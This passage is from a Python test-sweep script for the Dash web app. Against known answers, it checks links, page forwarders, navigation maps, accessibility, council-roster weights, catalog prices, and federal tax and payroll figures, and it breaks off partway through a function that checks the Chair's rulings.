"""sweep.py — the standing sweep for the CEO area and the eleven standalones (Item 485; eleven since Item 509).

  python3 sweep/sweep.py            run every check on this checkout; exit 1 on any fault
  python3 sweep/sweep.py --quick    one CEO screen per sub-dropdown instead of all 54
  python3 sweep/sweep.py --control  known-answer control: plant a missing link and a thrown error in a copy, and a
                                    screen listed for the sweep that is not in the sidebar, and a sidebar screen no dropdown holds, and a Brain signal that cannot trip; the sweep must report all five, or the control fails

Checks: (1) every local link target on the standalones, apps.html and links.html exists; (2) every standalone page
loads without errors, every button is clicked and every download opens; (3) every CEO screen opens without page
errors and its Excel export downloads and opens; the CEO pack opens; (4, Item 488) every header after CEO is a dropdown,
every screen in sweep/nav-screens.json opens from its dropdown without page errors, open state survives a reload, the palette
finds a screen, the Brain and Second Seat buttons go, and 400px does not scroll sideways; (5, Item 489) every new Brain signal reads clear on one planted book and tripped on another. (6, Item 496) every screen has a home: a sidebar place, a twin, or a parent whose path ends in the sidebar, and every screen opened by its
address shows its path, and every parent lists the screens inside it. Outside web addresses are listed, not fetched,
(7, Item 497) the council ballot runs by the app's own rule and meets its known answers. (10, Item 500) Bella finds screens and answers money questions by known answer; (11, Items 501 and 508) the ground view reads a fixture of market pages to its known answer, and Bella's picks and held drafts meet theirs;
(9, Item 499) the Q1 tile, Follow-ups, the book bridge and the client reply meet
known answers; (12, Item 523) Dash Performance meets its known answers: coverage worked out outside the app, GitHub fixtures, speed, use never sent, outcome, home card; (8, Item 498) the palette opens
quickly and keeps typed text; accessibility adds a daily seventh of all screens. Outside addresses are listed, not fetched, so the sweep is the same on any network; the live-site read-back after a push covers them.
"""
import re, json, os, re, shutil, socket, subprocess, sys, tempfile, threading, http.server, functools, glob

HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
PAGES = ['app-%s.html' % k for k in 'crm growth mentorship portal books legal learn'.split()]   # Items 593, 596: the seven customer products on dash-product.js
# Item 593: the retired standalones and the older forwarding pages, each with the page it now opens (Master Standalone Build Brief, Revision 2)
RETIRED = {'app-command.html': 'app-crm.html', 'app-people.html': 'app-ascend.html', 'app-acquisitions.html': 'app-growth.html',
           'app-projects.html': 'apps.html', 'app-connectors.html': 'apps.html', 'app-brain.html': 'app-crm.html', 'app-one.html': 'app-crm.html', 'app-founders.html': 'app-crm.html',
           'app-offerings.html': 'app-crm.html', 'app-compliance.html': 'app-legal.html', 'app-fractionals.html': 'app-legal.html'}

def links(root):
    refs = set()
    for f in PAGES + list(RETIRED) + ['dash-product.js', 'apps.html', 'links.html']:
        t = open(os.path.join(root, f), encoding='utf-8').read()
        refs |= set(re.findall(r'''(?:href|src)\s*[=:]\s*["']([^"'#?]+\.(?:html|js|xlsx|docx|pdf))''', t))
    local = sorted(r for r in refs if not r.startswith('http'))
    missing = [r for r in local if not os.path.exists(os.path.join(root, r))]
    return len(local), missing

def opens(files):
    from openpyxl import load_workbook
    bad = []
    for f in files:
        if not f.endswith('.xlsx'): continue
        try:
            wb = load_workbook(f)
            if not any(c.value is not None for ws in wb.worksheets for row in ws.iter_rows() for c in row): bad.append((f, 'empty'))
        except Exception as e: bad.append((f, str(e)[:60]))
    return bad

def serve(root):
    s = socket.socket(); s.bind(('127.0.0.1', 0)); port = s.getsockname()[1]; s.close()
    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
    h = functools.partial(Quiet, directory=root)
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', port), h); threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, 'http://127.0.0.1:%d/' % port

def _method(src, name):
    i = src.index('\n  ' + name + '('); j = src.index('{', i); d = 0
    for k in range(j, len(src)):
        d += {'{': 1, '}': -1}.get(src[k], 0)
        if d == 0: return src[i + 3:k + 1]
    raise ValueError(name)

def navmap(root):
    """Item 488: the header-to-screen map read from the app itself. Every screen in a dropdown header's sidebar list must sit in
    exactly one of its dropdowns, and nav-screens.json must match the app, so a screen can neither vanish nor go unswept."""
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    js = 'const o={' + ','.join(_method(src, m) for m in ('_navTree', '_x472Subs', '_x488Subs')) + '};const t=o._navTree({});const d=Object.assign({CEO:o._x472Subs()},o._x488Subs());process.stdout.write(JSON.stringify({t:t.map(g=>[g[0],g[1].map(x=>x[0])]),d:Object.fromEntries(Object.entries(d).map(([h,v])=>[h,v.map(x=>[x[0],x[2]])]))}))'
    r = subprocess.run(['node', '-e', js], capture_output=True, text=True)
    if r.returncode: return ['sidebar map could not be read: ' + (r.stderr.strip().splitlines() or ['?'])[-1][:120]]
    m = json.loads(r.stdout); faults = []
    for hd, ids in m['t']:
        if hd not in m['d']: continue
        dd = [i for _, xs in m['d'][hd] for i in xs]
        for i in ids:
            if dd.count(i) != 1: faults.append('sidebar map: %s sits in %d dropdowns of %s' % (i, dd.count(i), hd))
        for i in dd:
            if i not in ids: faults.append('sidebar map: %s is in a %s dropdown but not in its sidebar list' % (i, hd))
    js_ = json.load(open(os.path.join(root, 'sweep', 'nav-screens.json'), encoding='utf-8'))
    want = [[hd, [[sl, xs] for sl, xs in v]] for hd, v in m['d'].items() if hd != 'CEO']
    have = [[hd, [[sl, [x[0] for x in xs]] for sl, xs in v]] for hd, v in js_]
    if want != have: faults.append('sidebar map: nav-screens.json does not match the app')
    print('sidebar map: %d headers, %d dropdown headers, faults %d' % (len(m['t']), len(m['d']), len(faults)))
    return faults

def nav(root, base, out):
    r = subprocess.run(['node', os.path.join(HERE, 'nav.js'), base + 'index.html', os.path.join(root, 'sweep', 'nav-screens.json'), out + '/nav'], capture_output=True, text=True)
    print('nav: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:400])
    return ['sidebar sweep reported faults: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:600]] if r.returncode else []

def signals(root, base, out):
    """Item 489: the new Brain signals, by known answer. A planted book restored through Dash's own restore control must read clear on
    every new signal, a second must read tripped, and the pipeline signal must name the BD lead."""
    r = subprocess.run(['node', os.path.join(HERE, 'signals.js'), base + 'index.html', os.path.join(root, 'sweep', 'nav-screens.json'), out + '/signals'], capture_output=True, text=True)
    print('signals: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:400])
    return ['Brain signal plants failed: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:400]] if r.returncode else []

def deadbtn(root, base, out):
    """Item 494: no dead button. Every control once found dead or flash-only must now open, change, print, copy, focus or move."""
    r = subprocess.run(['node', os.path.join(HERE, 'deadbtn.js'), base + 'index.html', os.path.join(root, 'sweep', 'dead-controls.json'), out + '/dead.json'], capture_output=True, text=True)
    print('deadbtn: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:400])
    return ['dead or flash-only controls: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:600]] if r.returncode else []

def a11y(root, base, out):
    """Item 494: accessibility. axe-core on every listed screen; critical and serious findings above the baseline are a fault."""
    lst = os.path.join(root, 'sweep', 'a11y-screens.json')
    try:   # Item 498: plus a rotating seventh of every screen with a home, so each is checked within a week of pushes
        import datetime; sys.path.insert(0, ROOT); from codec import decode
        src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
        grab = lambda n: json.loads(re.search(r'static get ' + n + r'\(\) \{ (?:/\*.*?\*/ )?return (\{.*?\}); \}', src).group(1))
        allv = sorted(set(grab('DR_HOME')) | set(grab('DR_PARENT'))); day = int(os.environ.get('A11Y_DAY', datetime.date.today().timetuple().tm_yday))
        base_l = json.load(open(lst, encoding='utf-8')); rot = [v for i, v in enumerate(allv) if i % 7 == day % 7 and v not in base_l]
        lst = os.path.join(out, 'a11y-today.json'); json.dump(base_l + rot, open(lst, 'w')); print('a11y: %d listed screens plus %d in today\'s rotation (day %d of 7)' % (len(base_l), len(rot), day % 7))
    except Exception as e: print('a11y: rotation not built, listed screens only: ' + str(e)[:80])
    r = subprocess.run(['node', os.path.join(HERE, 'a11y.js'), base + 'index.html', lst, os.path.join(root, 'sweep', 'a11y-baseline.json'), out + '/a11y.json'], capture_output=True, text=True)
    print('a11y: ' + (r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'no output'])[-1][:400])
    return ['accessibility above baseline: ' + (r.stdout.strip().splitlines() or ['no output'])[-1][:400]] if r.returncode else []

def names(root):
    """Item 495: one name per screen. Two screens may share a title only when one is a declared twin (DR_TWINS) of the other."""
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    ti = src.find('_titleMap = {'); tm = re.findall(r"\n\s*([A-Za-z0-9]+): \['([^']+)'", src[ti:ti + 400000])
    m = re.search(r'static get DR_TWINS\(\) \{ return (\{.*?\}); \}', src); tw = json.loads(m.group(1)) if m else {}
    from collections import Counter as _C
    kc = _C(k for k, _ in tm); tm = [(k, v) for k, v in tm if kc[k] == 1]
    by = {}
    for k, v in tm:
        if k in tw or k == 'tourTitle': continue
        by.setdefault(v, []).append(k)
    dup = {v: ks for v, ks in by.items() if len(ks) > 1}
    print('names: %d titled screens, %d twins, %d shared titles %s' % (len(tm), len(tw), len(dup), list(dup.items())[:4]))
    return ['screen name shared: %s by %s' % (v, ', '.join(ks)) for v, ks in dup.items()]

NOT_SCREENS = ['annual', 'custom', 'cy2027', 'rows', 'tourBody', 'tourTitle', 'ytd']   # Item 496 audit: title-map keys that are not screens (text blocks, prompts and labels); none renders a screen of its own

def homes(root, base=None, out=None):
    """Item 496: every screen has a home. Each titled screen sits in the sidebar (DR_HOME, which must match the app's sidebar exactly),
    is a declared twin, or has a parent (DR_PARENT) whose chain ends in the sidebar. Then every screen is opened by its address: its path
    must be on top and name its parent, and every parent must list exactly the screens inside it."""
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    def grab(name):
        m = re.search(r'static get ' + name + r'\(\) \{ (?:/\*.*?\*/ )?return (\{.*?\}); \}', src)
        return json.loads(m.group(1)) if m else None
    tw, home, par = grab('DR_TWINS') or {}, grab('DR_HOME'), grab('DR_PARENT')
    if home is None or par is None: return ['homes: DR_HOME or DR_PARENT is missing from the app']
    js = 'const o={' + ','.join(_method(src, m) for m in ('_navTree', '_x472Subs', '_x488Subs')) + '};const t=o._navTree({});const d=Object.assign({CEO:o._x472Subs()},o._x488Subs());process.stdout.write(JSON.stringify({t:t.map(g=>[g[0],g[1].map(x=>[x[0],x[1]])]),d:Object.fromEntries(Object.entries(d).map(([h,v])=>[h,v.map(x=>[x[0],x[2]])]))}))'
    r = subprocess.run(['node', '-e', js], capture_output=True, text=True)
    if r.returncode: return ['homes: sidebar could not be read']
    m = json.loads(r.stdout); want = {}
    for hd, ids in m['t']:
        sub = {i: sl for sl, ys in m['d'].get(hd, []) for i in ys}
        for i, lb in ids: want[i] = [hd, sub.get(i, ''), lb]
    faults = []
    for k in sorted(set(want) | set(home)):
        if want.get(k) != home.get(k): faults.append('homes: sidebar place of %s is %s in the app but %s in DR_HOME' % (k, want.get(k), home.get(k)))
    ti = src.find('_titleMap = {'); tm = re.findall(r"\n\s*([A-Za-z0-9]+): \['([^']+)'", src[ti:ti + 400000])
    from collections import Counter as _C
    def _u(v):
        try: return json.loads('"' + v.replace('"', '\"') + '"')
        except Exception: return v
    kc = _C(k for k, _ in tm); title = {k: _u(v) for k, v in tm if kc[k] == 1}
    for k in sorted(title):
        if k in NOT_SCREENS or k in home or k in tw: continue
        if k not in par: faults.append('homes: screen has no home: ' + k)
    for k, v in par.items():
        if k in home: faults.append('homes: %s is in the sidebar and also has a parent' % k)
        x, n = k, 0
        while x not in home and n < 11: x = par.get(x); n += 1
        if x not in home: faults.append('homes: path from %s never reaches the sidebar' % k)
    kids = _C(par.values())
    nm = lambda x: home[x][2] if x in home and len(home[x]) > 2 and home[x][2] else title.get(x, x)
    plan = [[i, kids.get(i, 0), nm(par[i]) if i in par else None] for i in sorted(set(home) | set(par)) if i not in tw]
    print('homes: %d sidebar screens, %d inside screens with a parent, %d twins, %d parents, static faults %d' % (len(home), len(par), len(tw), len(kids), len(faults)))
    if base and out:
        pf = os.path.join(out, 'homes-plan.json'); json.dump(plan, open(pf, 'w'))
        r = subprocess.run(['node', os.path.join(HERE, 'homes.js'), base + 'index.html', pf, out + '/homes.json'], capture_output=True, text=True)
        print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'homes: no output'])[-1][:600])
        if r.returncode: faults.append((r.stdout.strip().splitlines() or ['no output'])[-1][:600])
    return faults

def ballot(root, base, out):
    """Item 497: the council ballot runs outside the app by the app's own rule. Known answers: the ballot on the council's own action
    matches the council screen to the seat, the roster is 72 seats at 737.0, a book with every date owned and a reconciliation on file turns
    all four governing seats to agree, and a book with an unowned compliance date and no reconciliation turns all four to dissent."""
    r = subprocess.run(['node', os.path.join(HERE, 'ballot.js'), base + 'index.html', '--probe', '--out', out + '/ballot-probe.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'ballot: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['ballot probe: no output'])[-1][:600]] if r.returncode else []

def speed(root, base, out):
    """Item 498: the command palette opens within 3 s, keeps every typed character, its list follows the text within 4 s of typing
    15 characters, and an arrow then Enter opens the chosen line. The limits are generous for a shared runner; the typed-text check is exact."""
    r = subprocess.run(['node', os.path.join(HERE, 'speed.js'), base + 'index.html', out + '/speed.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'speed: no output'])[-1][:500])
    return [(r.stdout.strip().splitlines() or ['speed: no output'])[-1][:500]] if r.returncode else []

def nerve(root, base, out):
    """Item 499: the Q1 tile, Follow-ups, the book bridge to the standalones and dashboards, and the client reply, each by known answer
    through Dash's own restore control."""
    r = subprocess.run(['node', os.path.join(HERE, 'nerve.js'), base + 'index.html', out + '/nerve.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'nerve: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['nerve: no output'])[-1][:600]] if r.returncode else []

def roster(root):
    """Item 521: the council roster as ruled 29 Nov 2026. Known answers (Chair ruling 8 Dec 2026): 67 advisory seats at weight 678 (with the Chair at 15 and four governing
    seats at 11, 72 seats at 737); the Chief Advisor (13) opens the advisory list, then the platform and velocity seats (12) and business development (11); no trace of the retired Edick seat in the
    shipped files; the public council page carries the same seat and the same order."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; faults = []
    i = src.find('_lensWeights() { return '); Wt = json.loads(src[i + 24:src.find('; }', i)])
    i = src.find('_lensKeys() { return ['); j = src.find(']; }', i); ks = re.findall(r"""\[\s*['"](\w+)['"]""", src[i + 22:j]); board = [k for k in ks if k in Wt]
    if len(board) != 67 or sum(Wt[k] for k in board) != 678 or [Wt[k] for k in board[:4]] != [13, 12, 12, 11]: faults.append('roster: advisory list holds %d seats at weight %d, wanted 67 at 678 (72 at 737 with the Chair and governing seats), executive weights 13, 12, 12, 11' % (len(board), sum(Wt[k] for k in board)))
    want = ['mindset', 'platform', 'velocity', 'sales', 'planverify', 'swlev', 'userplat', 'learn', 'companion', 'frontier', 'trust']   # Item 530: the Chief Advisor to the Chair opens the list
    if board[:11] != want: faults.append('roster: the list opens ' + ', '.join(board[:11]) + ', wanted ' + ', '.join(want))
    for fn in ['index.html', 'founders-council.html', 'links.html']:
        txt = src if fn == 'index.html' else open(os.path.join(root, fn), encoding='utf-8').read()
        for m in re.finditer(r"(?<![A-Za-z])edick(?![A-Za-z@])|Edward Edick|Ed\u201d Edick|Ed” Edick", txt): faults.append('roster: retired Edick seat still named in ' + fn + ' near: ' + txt[max(0, m.start() - 40):m.start() + 20].replace('\n', ' ')); break
    fc = open(os.path.join(root, 'founders-council.html'), encoding='utf-8').read(); nm = re.findall(r'font-weight: 600;\\">([^<\\]+?)(?: <span|<\\u002F)', fc)
    if len(nm) != 72 or nm[1] != 'Chief Advisor to the Chair' or nm[2:4] != ['Platform', 'Velocity'] or nm[4] != 'Legal seat L1 · legal' or nm[8] != 'Sales cure all': faults.append('roster: the council page holds %d seats, seat 2 is %s and the advisory list opens with %s' % (len(nm), nm[1:2], nm[6:8]))
    print('roster: ' + ('; '.join(faults) if faults else '72 seats at 737; the Chief Advisor to the Chair (13) opens the advisory list, then the platform and velocity seats (12) and business development (11); no trace of the Edick seat; the council page agrees'))
    return faults

def carries(root):
    """Item 504, retired in Item 593: the "What this carries" links lived on the launcher standalones, which are now the six products on
    dash-product.js or forwarding pages. Each product's own screens are swept by known answer (products)."""
    print('carries: retired with the launcher standalones (Item 593)')
    return []

def forwarders(root):
    """Item 593: every retired standalone and older forwarding page sends its address on to the page that now holds its tools."""
    bad = []
    for f, to in sorted(RETIRED.items()):
        p = os.path.join(root, f)
        if not os.path.exists(p): bad.append('forwarder: %s is gone, so its old address breaks' % f); continue
        t = open(p, encoding='utf-8').read()
        m = re.search(r'http-equiv="refresh" content="0; url=([^"#]+)', t)
        if not m or m.group(1) != to: bad.append('forwarder: %s opens %s, wanted %s' % (f, m.group(1) if m else 'nothing', to))
        elif not os.path.exists(os.path.join(root, to)): bad.append('forwarder: %s opens %s, which is missing' % (f, to))
        if 'standalone-kit.js' in t or 'DashKit' in t: bad.append('forwarder: %s still loads the retired kit' % f)
    print('forwarders: %d retired pages, each opening its new home' % len(RETIRED) if not bad else '; '.join(bad))
    return bad

def mentorcat(root):
    """Item 532, revised in Item 593: Dash Raptor's catalog lists Dash Mentorship's three member tiers at the approved prices (1 Dec 2026), and
    the Dash Mentorship product shows no price at all (Chair ruling, 13 Dec 2026: Mentorship prices live in Dash Raptor only)."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    m = re.search(r'\{"name": "Dash Mentorship", .*?"services": (\[\[.*?\]\]), "improves"', src, re.S)
    if not m: print('mentorship catalog: no Dash Mentorship family in the catalog'); return ['mentorship catalog: no Dash Mentorship family in the catalog']
    cat = {x[0]: x[2] for x in json.loads(m.group(1))}
    WANT = [('Community', '$99 monthly'), ('Seat member', '$600 monthly'), ('Mastermind', '$900 monthly')]   # approved 1 Dec 2026, typed here as the known answer
    bad = []
    for name, price in WANT:
        line = [k for k in cat if k.startswith('Dash Mentorship ' + name)]
        if not line: bad.append('mentorship catalog: no %s line' % name)
        elif cat[line[0]] != price: bad.append('mentorship catalog: %s reads %s, approved %s' % (name, cat[line[0]], price))
    pg = open(os.path.join(root, 'app-mentorship.html'), encoding='utf-8').read()
    hit = re.search(r'\$\s?\d[\d,]*', pg)
    if hit: bad.append('mentorship: the page shows a price (%s); Dash Mentorship prices live in Dash Raptor only' % hit.group(0))
    if not re.search(r"static MENTOR_WINDOW = Object\.freeze\(\{ days: \[", src): bad.append('mentorship window: Dash declares no session window')
    print('mentorship catalog: the three member tiers at the approved prices in Dash Raptor; no price on the Dash Mentorship page' if not bad else '; '.join(bad))
    return bad

def statutory(root):
    """Item 531 Pass 5: the federal figures Dash applies are the published ones for the year on its labels.
    Known answers, single filer, taxable years beginning in 2026 (Rev. Proc. 2025-32, section 4.01 Table 3): the tax at the top of each
    bracket is the base amount the procedure prints for the next bracket. Dash types no base amount, it works the tax up the rows, so each
    figure is reached two ways. Also read: the standard deduction (section 4.14), the section 199A threshold (section 4.26), the 1099-NEC
    threshold for 2026 payments (Instructions for Forms 1099-MISC and 1099-NEC, Rev. December 2026) and the most a late information return
    due in 2027 costs (IRS, Information return penalties). Then: the estimate reads the table, every year printed beside single-filer is
    the table's year, the three vendor lists are cut at the table's threshold, and no line pairs a 1099 with another dollar figure."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; bad = []
    a = re.search(r'static get FEDTAX\(\) \{[^\n]*\n', src); b = re.search(r'static fedTax\(x\) \{[^\n]*\n', src); c = re.search(r'static seTax\(base\) \{[^\n]*\n', src)
    if not a or not b or not c: return ['statutory: the app holds no federal table to read']
    pr = re.search(r'static payRates\(s\) \{[^\n]*\n', src); pc = re.search(r'static payCalc\(e, R, gross\) \{[^\n]*\n', src)   # Item 548
    if not pr or not pc: return ['statutory: the app holds no payroll rate source to read (payRates, payCalc)']
    PUB = [(12400, 1240), (50400, 5800), (105700, 17966), (201775, 41024), (256225, 58448), (640600, 192979.25), (0, 0), (30000, 3352)]
    SE = [(92350, 14129.55), (184500, 28228.5), (300000, 31578), (0, 0)]   # 12.4% to the 2026 wage base of $184,500, plus 2.9% on all of it
    # Item 548 known answers, one employee and one period of $10,000: the firm book at $180,000 year to date (Social Security stops at the $184,500 base, so $4,500 x 6.2% = $279; FUTA and Florida are spent); a fresh customer book (state Not run); the same customer with Ohio at 3.1% on $9,000 and nothing year to date ($7,000 x 0.6% = $42 FUTA, $9,000 x 3.1% = $279 state)
    PAY = [('firm', {}, 180000, {'ss': 279, 'med': 145, 'fed': 1200, 'erFuta': 0, 'erSuta': 0, 'sutaOk': True}), ('customer', {}, 0, {'ss': 620, 'med': 145, 'erFuta': 42, 'erSuta': 0, 'sutaOk': False}), ('customer', {'sutaState': 'Ohio', 'sutaRate': '3.1', 'sutaBase': '9000'}, 0, {'ss': 620, 'erFuta': 42, 'erSuta': 279, 'sutaOk': True})]
    js = 'class Component { static BM = "firm"; static get BOOKMODE() { return Component.BM; } %s %s %s %s %s }\nconst F = Component.FEDTAX; const pay = %s.map(([bm, y, ytd]) => { Component.BM = bm; const R = Component.payRates({ y27: y }); const c = Component.payCalc({ ytdGross: ytd }, R, 10000); return Object.assign({}, c, { sutaOk: R.sutaOk, note: R.burdenNote }); }); Component.BM = "firm"; console.log(JSON.stringify(Object.assign({}, F, { rows: null, tax: %s.map(x => Component.fedTax(x)), se: %s.map(x => Component.seTax(x)), pay })));' % (a.group(0), c.group(0), b.group(0), pr.group(0), pc.group(0), json.dumps([[bm, y, ytd] for bm, y, ytd, _ in PAY]), json.dumps([x for x, _ in PUB]), json.dumps([x for x, _ in SE]))
    r = subprocess.run(['node', '-e', js], capture_output=True, text=True)
    try: got = json.loads(r.stdout)
    except Exception: return ['statutory: the federal table could not be run (%s)' % (r.stderr.strip().splitlines() or ['no output'])[-1][:200]]
    WANT = [('year', 2026, 'the tax year'), ('std', 16100, 'the standard deduction'), ('qbiAt', 201750, 'the section 199A threshold'), ('nec', 2000, 'the 1099-NEC threshold'), ('necLate', 340, 'the late information return figure'), ('ssBase', 184500, 'the Social Security wage base'),
            ('fica', 0.062, 'the Social Security rate (IRS Topic 751)'), ('medi', 0.0145, 'the Medicare rate (IRS Topic 751)'), ('futa', 0.006, 'the FUTA rate after the 5.4% credit (IRS Topic 759)'), ('futaBase', 7000, 'the FUTA wage base (IRS Topic 759)'),
            ('s179', 2560000, 'the section 179 limit (Rev. Proc. 2025-32 section 4.24)'), ('s179Phase', 4090000, 'the section 179 phase-out (Rev. Proc. 2025-32 section 4.24)'), ('s179Suv', 32000, 'the section 179 SUV cap (Rev. Proc. 2025-32 section 4.24)'),
            ('k401', 24500, 'the 401(k) deferral (IR-2025-111)'), ('k415', 72000, 'the section 415(c) cap (IRS COLA 2026)'), ('sepComp', 360000, 'the compensation cap (IRS COLA 2026)'), ('sepSelf', 0.2, 'the self-employed SEP rate (Publication 560 rate table)'), ('sepPlan', 0.25, 'the SEP plan rate (IRS SEP limits)')]   # Item 548, read 5 Dec 2026
    for k, v, name in WANT:
        if got.get(k) != v: bad.append('statutory: %s reads %s, the published figure is %s' % (name, got.get(k), v))
    tax = got.get('tax') or []
    if len(tax) != len(PUB): bad.append('statutory: %d tax readings came back, wanted %d' % (len(tax), len(PUB)))
    for (x, want), t in zip(PUB, tax):
        if not isinstance(t, (int, float)) or abs(t - want) > 0.005: bad.append('statutory: tax on $%s reads $%s, Rev. Proc. 2025-32 gives $%s' % (format(x, ','), t, format(want, ',')))
    se = got.get('se') or []
    if len(se) != len(SE): bad.append('statutory: %d self-employment readings came back, wanted %d' % (len(se), len(SE)))
    for (x, want), t in zip(SE, se):
        if not isinstance(t, (int, float)) or abs(t - want) > 0.005: bad.append('statutory: self-employment tax on $%s of earnings reads $%s, the two rates and the wage base give $%s' % (format(x, ','), t, format(want, ',')))
    pay = got.get('pay') or []   # Item 548
    if len(pay) != len(PAY): bad.append('statutory: %d payroll readings came back, wanted %d' % (len(pay), len(PAY)))
    for (bm, y, ytd, want), g in zip(PAY, pay):
        for k, v in want.items():
            gv = g.get(k)
            if (isinstance(v, bool) and gv is not v) or (not isinstance(v, bool) and (not isinstance(gv, (int, float)) or abs(gv - v) > 0.005)): bad.append('statutory: payroll in a %s book%s with $%s year to date reads %s %s, the published rates give %s' % (bm, ' with ' + y['sutaState'] if y else '', format(ytd, ','), k, gv, v))
    if len(pay) > 1 and 'Not run' not in str(pay[1].get('note')): bad.append('statutory: a fresh customer book states a state unemployment rate it was never given (%s)' % pay[1].get('note'))
    for lit, why in [('0.027', 'a state unemployment rate typed into a screen'), ('0.0765', 'an employer FICA rate typed into a screen'), ('gross * 0.12', 'federal withholding typed into a screen'), ('empTax * 0.45', 'a withholding share typed into a screen'), ('Up to 25% of net SE earnings', 'the SEP line gives the employee rate to the self-employed'), ('M2(2560000)', 'a section 179 limit typed into a screen'), ('M2(24500)', 'a 401(k) figure typed into a screen'), ('M2(72000)', 'a 415(c) cap typed into a screen'), ('M2(32000)', 'an SUV cap typed into a screen'), ('$23,500 deferral', 'last year\u2019s 401(k) deferral'), ('Math.min(70000', 'last year\u2019s 415(c) cap')]:
        if lit in src: bad.append('statutory: %s (%s)' % (why, lit))
    if 'Math.min(_T.k415, Math.min(_T.k401, netAdj) + _T.sepSelf * netAdj)' not in src: bad.append('statutory: the retirement panel no longer reads the 401(k) and 415(c) figures from the table')
    if "row('§179 ' + _T5.year + ' limit', M2(_T5.s179), 0)" not in src: bad.append('statutory: the Startup report no longer reads the section 179 limit from the table')
    if "{ period: 'Q2 2026', date: 'Jun 15, 2026'" not in src or "{ q: 'Q2', due: 'Jun 15' }" not in src or re.search(r"Jun 16", src): bad.append('statutory: the second estimated payment does not read 15 June, the date on the IRS 2026 second-quarter calendar')   # Item 546
    if 'const se = Component.seTax(seNet);' not in src: bad.append('statutory: the Year-end tax estimate works self-employment tax without the wage base')
    if 'seven where equipment is depreciated' in src: bad.append('statutory: the receipt note gives a seven-year rule for equipment that the IRS record-keeping page does not')
    if 'const taxable = Math.max(0, qbiBase - qbi - FT.std);' not in src or 'const fed = Component.fedTax(taxable);' not in src: bad.append('statutory: the Year-end tax estimate no longer reads the federal table')
    yrs = sorted(set(re.findall(r'(\d{4}) single[- ]filer', src)) - {str(got.get('year'))})
    if yrs: bad.append('statutory: a screen prints %s beside single-filer, the table is for %s' % (', '.join(yrs), got.get('year')))
    if src.count('>= Component.FEDTAX.nec') != 3 or re.search(r'(paidBy|byV)\[v\]\s*>=\s*\d', src): bad.append('statutory: a vendor list is cut at a typed figure, not the table’s 1099-NEC threshold')
    if '.length * Component.FEDTAX.necLate,' not in src: bad.append('statutory: the late 1099 exposure is worked from a typed figure')
    ok = {got.get('nec'), got.get('necLate')}
    for m in re.finditer(r"1099[^'\"<]{0,80}?\$([\d,]+)(?![\d,KkMm])|\$([\d,]+)(?![\d,KkMm])[^'\"<]{0,80}?1099", src):
        amt = int((m.group(1) or m.group(2)).replace(',', '') or 0)
        if amt not in ok: bad.append('statutory: a line pairs a 1099 with $%s: %s' % (format(amt, ','), re.sub(r'\s+', ' ', m.group(0))[:90]))
    for m in re.finditer(r"(?:[Cc]ontractors?|[Vv]endors?|vendor\(s\)|payee|Anyone)[^<\]\n]{0,40}?(?:paid|over|reached|at)\s+\$([\d,]+)(?![\d,KkMm])", src):
        amt = int(m.group(1).replace(',', '') or 0)
        if amt != got.get('nec'): bad.append('statutory: a line sets the payee figure at $%s, the table\u2019s 1099-NEC threshold is $%s: %s' % (format(amt, ','), format(got.get('nec') or 0, ','), re.sub(r'\s+', ' ', m.group(0))[:90]))
    for m in re.finditer(r"(?:1099|[Cc]ontractors? paid|payee|Anyone paid)[^\n\]]{0,160}?\bM2?\((\d+)\)", src):
        bad.append('statutory: a line about a 1099 payee prints a typed figure, M(%s), not the table\u2019s: %s' % (m.group(1), re.sub(r'\s+', ' ', m.group(0))[:90]))
    print('statutory: the federal table is for %s and meets %d published figures; %d tax readings tie to Rev. Proc. 2025-32; %d payroll readings tie to the published rates, and a fresh customer book reads its state rate as Not run' % (got.get('year'), len(WANT), len(PUB), len(PAY)) if not bad else '; '.join(bad))
    return bad

def rulings(root):
    """Item 534: the Chair's rulings that are wording or routing stay as ruled. Each line here is one ruling of 1 or 2 Dec 2026, read in the
    shipped files: Dash Books is the system of record; Dash Learn does not call a priced programme unpaid; the firm's floor draw posts through
    Bookkeeping; the capital map states no finding it does not read; rule titles are plain words; an empty journal entry is refused in both
    books; a brand-new book takes the catalog's families; a cancelled sweep is neither pass nor failure; the two lane targets are set."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; learn = open(os.path.join(root, 'app-learn.html'), encoding='utf-8').read(); bad = []
    def no(text, what, where=None):
        if text in (src if where is None else where): bad.append('rulings: ' + what)
    def yes(text, what, n=None):
        c = src.count(text)
        if (c < 1) if n is None else (c != n): bad.append('rulings: ' + what)
    no('QuickBooks Online is the system of record', 'the app still names QuickBooks as the system of record'); no("value: 'QuickBooks Online', note: 'System of record", 'the accounting-path card still names QuickBooks as the system of record')
